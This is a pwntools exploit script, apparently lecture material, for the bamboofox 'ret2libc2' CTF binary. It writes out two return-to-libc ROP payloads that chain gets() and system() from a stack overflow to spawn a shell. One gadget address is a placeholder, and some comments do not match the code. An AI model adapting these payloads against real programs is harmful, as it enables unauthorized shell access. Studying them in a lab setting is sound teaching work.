#!/usr/bin/env python3
"""
ret2libc2 — 连续两次函数调用（写入数据 + 调用 system）
=====================================================
程序：bamboofox 提供的 ret2libc2（32 位 i386 ELF）

漏洞：main() 中 gets() 栈溢出；另有 gets() 可用于向 bss 段写入字符串。
利用思路（课件 P53-58 两种方案对比）：

方案一（课件 P53）：
  栈布局：
    [padding][gets@plt][system@plt][bss_buf][bss_buf]
    - gets@plt  作为第一跳返回地址，调用 gets(bss_buf)，把 "/bin/sh" 写入 bss_buf
    - system@plt 作为 gets 的返回地址，调用 system(bss_buf)
    - 第一个 bss_buf 是 gets 的参数，第二个 bss_buf 是 system 的参数
  问题：system 把 bss_buf 当参数时，需要正确的栈对齐。

方案二（课件 P56，使用 ppr gadget）：
  栈布局：
    [padding][gets@plt][ppr_gadget][bss_buf][system@plt][deadbeef][bss_buf]
    - ppr = "pop reg; pop reg; ret" gadget，用于在 gets 调用结束后清理栈参数
    - 更清晰地分离两个函数调用的栈帧
  优点：栈帧逻辑清晰，每次函数调用后通过 ppr 恢复栈平衡。

两种方案比较：
  方案一更简洁，但要求两次调用的参数恰好能复用同一个地址。
  方案二更通用，参数清理明确，适合更长的 ROP 链。
"""

from pwn import *

BINARY = './binaries/ret2libc2'

def exploit_v1():
    """方案一：参数共用（P53）"""
    elf = ELF(BINARY)
    p = process(BINARY)

    system_plt = elf.plt['system']
    gets_plt   = elf.plt['gets']
    bss_buf    = elf.bss() + 0x100

    offset = 0x6c + 4

    # 布局：gets(bss_buf) → system(bss_buf)
    # 注意栈的结构：
    #   gets 看到的栈：
    #     [gets@plt CALL: return addr = system_plt]
    #     [param1 = bss_buf]      ← 也是 system 的 param1
    #   system 看到的栈：
    #     [system@plt CALL: return addr = deadbeef]
    #     [param1 = bss_buf]      ← 对应 (1) 中的 bss_buf
    payload = flat([
        b'A' * offset,
        gets_plt,
        system_plt,
        bss_buf,
        bss_buf,
    ])

    log.info("[v1] payload built")
    p.recvuntil(b'Something is here')
    p.sendline(payload)
    sleep(0.1)
    p.sendline(b'/bin/sh\x00')
    p.interactive()


def exploit_v2():
    """方案二：pop-pop-ret gadget 清理参数（P56）"""
    elf = ELF(BINARY)
    p = process(BINARY)

    system_plt = elf.plt['system']
    gets_plt   = elf.plt['gets']
    bss_buf    = elf.bss() + 0x100

    # 需要找 "pop reg; pop reg; ret" gadget
    # ROPgadget --binary ret2libc2 --only "pop|ret"
    ppr_gadget = 0x0804843d  # 示例地址，需按实际调整

    offset = 0x6c + 4

    # 布局（P56 课件方案）：
    #   gets(bss_buf) ← ppr 清理 → system(bss_buf)
    payload = flat([
        b'A' * offset,
        gets_plt,
        ppr_gadget,   # gets 返回后 pop 两次参数，ret 进入 system_plt
        bss_buf,      # gets 的参数（会被 ppr pop 掉）
        0xdeadbeef,   # 被 ppr 的第二个 pop 弹出（占位）
        system_plt,
        0xdeadbeef,   # system 的假返回地址
        bss_buf,      # system 的参数
    ])

    log.info("[v2] payload built")
    p.recvuntil(b'Something is here')
    p.sendline(payload)
    sleep(0.1)
    p.sendline(b'/bin/sh\x00')
    p.interactive()


if __name__ == '__main__':
    # 默认运行方案一，可改为 exploit_v2()
    exploit_v1()
